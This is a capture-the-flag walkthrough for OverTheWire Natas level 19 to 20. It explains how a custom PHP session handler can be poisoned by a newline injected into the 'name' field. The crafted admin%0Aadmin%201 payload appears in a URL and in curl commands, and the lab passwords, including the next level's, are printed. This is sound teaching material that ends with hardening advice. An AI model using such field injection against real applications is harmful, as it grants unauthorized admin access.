---
title: "OverTheWire Natas — Level 19 → 20"
description: "A step by step tutorial for OverTheWire Natas Level 19 → 20."
pubDate: "2024-04-05"
slug: "overTheWire-Natas-Level-19-to-20"
category: "Web"
series: "natas"
seriesOrder: 20
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "cookies-sessions", "auth-bypass"]
officialUrl: "https://overthewire.org/wargames/natas/natas20.html"
comments: true
readingTime: 5
---

## Login

URL: [http://natas20.natas.labs.overthewire.org](http://natas20.natas.labs.overthewire.org)
Credentials: **natas19:p5mCvP7GS2K6Bmt3gqhM2Fc1A5T8MVyw**

```bash
# Using curl (optional):
curl -u natas19:p5mCvP7GS2K6Bmt3gqhM2Fc1A5T8MVyw 
  http://natas20.natas.labs.overthewire.org/
```

![homepage](/assets/images/natas/level-19-to-20/homepage.jpg)

---

## Task

This level replaces PHP's built-in session engine with a **custom session handler** that stores session data in flat files on disk. Our goal is to exploit how it serializes key/value pairs so we can smuggle `admin 1` directly into our own session file.

---

## A little bit of Theory

Normally, PHP uses its native `php` session serializer (producing entries like `name|s:5:"natas";`), which prefixes every string with an explicit byte length. Because lengths are tracked explicitly, newlines or spaces inside a value stay safely inside that value and can't spill over into a new key.

Natas 20 throws that safety away by registering custom handlers via `session_set_save_handler()`. From the source code, `mywrite()` serializes `$_SESSION` like this:

```php
foreach($_SESSION as $key => $value) {
    $data .= "$key $value\n";
}
```

* Each key/value pair is written to the session file as plain text, separated by a single space and terminated by a **newline (`\n`)**.
* On the next request, `myread()` loads that file, splits it on `\n` (`explode("\n", $data)`), and splits each line on the first space (`explode(" ", $line, 2)`) back into `$_SESSION[$key] = $value`.

Because neither `$key` nor `$value` is sanitized for newline bytes before hitting disk, any `\n` inside `$_SESSION["name"]` creates a brand-new record in the flat file. When PHP reads the file back, it has no way to distinguish a real `$_SESSION` key from a forged line smuggled inside `name`—classic **newline injection**.

The privilege check is straightforward:

```php
if ($_SESSION["admin"] == 1) {
   // print password
}
```

Notice the **two-request lifecycle** here, because it trips people up constantly when testing custom PHP session handlers:

```text
Request 1 (?name=admin\nadmin 1)
  ├─ session_start()  ──> myread() reads empty/old file (admin is NOT set yet)
  ├─ script runs      ──> sets $_SESSION["name"] = "admin\nadmin 1"
  └─ shutdown         ──> mywrite() flushes:
                             name admin
                             admin 1

Request 2 (reload with same PHPSESSID)
  ├─ session_start()  ──> myread() parses line 2 -> $_SESSION["admin"] = "1"
  └─ script runs      ──> $_SESSION["admin"] == 1 passes -> prints password!
```

Because `myread()` runs at `session_start()` near the top of the script and `mywrite()` only flushes `$_SESSION` to disk when the request finishes, injecting `admin 1` does not grant access on Request 1 itself. You have to send a **second request** with the same `PHPSESSID` cookie so `myread()` parses the poisoned file. Also note that `myread()` stores `"1"` as a string, which still passes `$_SESSION["admin"] == 1` thanks to PHP's loose equality (`"1" == 1` evaluates to `true`).

---

## Solution

### Step 1: Turn on debug

Visit the page with `?debug` appended so you can watch the custom session callbacks fire in real time inside the HTML output:

```
http://natas20.natas.labs.overthewire.org/index.php?debug
```

Enter a normal name like `natas` and submit → you’ll see `DEBUG` trace lines showing `myread()` and `mywrite()` reading and writing the flat-file format.

![debug](/assets/images/natas/level-19-to-20/debug.jpg)

---

### Step 2: Inject a newline

We send a specially crafted `name` parameter containing a URL-encoded newline and space:

```
admin%0Aadmin%201
```

* `%0A` → URL-encoded LF (`\n`) newline
* `%20` → URL-encoded space

So the full URL becomes:

```
http://natas20.natas.labs.overthewire.org/index.php?debug&name=admin%0Aadmin%201
```

When `mywrite()` runs at the end of this request, the session file on disk looks like:

```
name admin
admin 1
```

When `myread()` parses this file on the very next request, line 1 sets `$_SESSION["name"] = "admin"` and line 2 sets `$_SESSION["admin"] = "1"`.

---

### Step 3: Profit 🎉

Reload the page (keeping the same `PHPSESSID` cookie, and **without** re-submitting a normal `name` that would overwrite the file before you check it) → you’ll see the credentials for **natas21**.

![owned](/assets/images/natas/level-19-to-20/owned.jpg)

### Terminal alternative (`curl`)

If you prefer doing both steps cleanly from a shell without opening a browser, use `-c` to capture the `PHPSESSID` cookie on the injection request and `-b` to replay it on the second request:

```bash
# Request 1: poison the session file and save PHPSESSID
curl -s -c cookies.txt -u natas19:p5mCvP7GS2K6Bmt3gqhM2Fc1A5T8MVyw \
  "http://natas20.natas.labs.overthewire.org/index.php?debug&name=admin%0Aadmin%201" > /dev/null

# Request 2: trigger myread() on the poisoned session
curl -s -b cookies.txt -u natas19:p5mCvP7GS2K6Bmt3gqhM2Fc1A5T8MVyw \
  "http://natas20.natas.labs.overthewire.org/index.php?debug"
```

---

## Password

```
BPhv63cKE1lkQl04cE5CuFTzXe15NfiH
```

---

## Troubleshooting

* **Still not admin?** → Double-check the encoding (`%0A` for newline, `%20` for space). If you type `\n` literally into the HTML form input, the browser URL-encodes it as `%5Cn` (a literal backslash followed by `n`), not an actual newline byte. Send it in the URL bar, `curl`, or a proxy like Burp instead.
* **No debug output?** → Make sure you added `?debug` to the URL so the `DEBUG` helper prints the session trace.
* **Session not updating?** → Refresh or clear cookies to force a clean reload. With `curl`, forgetting `-c` and `-b` creates a brand-new anonymous session on every command, so the second call never reads the file poisoned by the first.

---

## Why this matters in production

Rolling a custom text-based serializer is a recurring root cause of injection flaws—not only in legacy PHP session handlers, but anywhere structured state is flattened with naive delimiters:

* **Line-delimited protocols & caches:** Letting unescaped `\r\n` reach Redis RESP commands, Memcached key/value writes, or HTTP response headers enables command/header smuggling (CWE-93 / CWE-113).
* **Log forging:** Allowing raw `\n` inside usernames or user-agents lets attackers fabricate fake entries in plain-text audit logs (CWE-117).

**Hardening fix:** Never build a delimiter-separated format for untrusted strings. Use length-prefixed encoding, `json_encode()` / `json_decode()`, or stick to PHP's native session serializer. If a line-based format is unavoidable, explicitly reject or strip `\r` and `\n` before serialization.

---

**Boom 🎉** You just exploited a **newline injection in custom session storage** to escalate to admin and recover the next password.

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
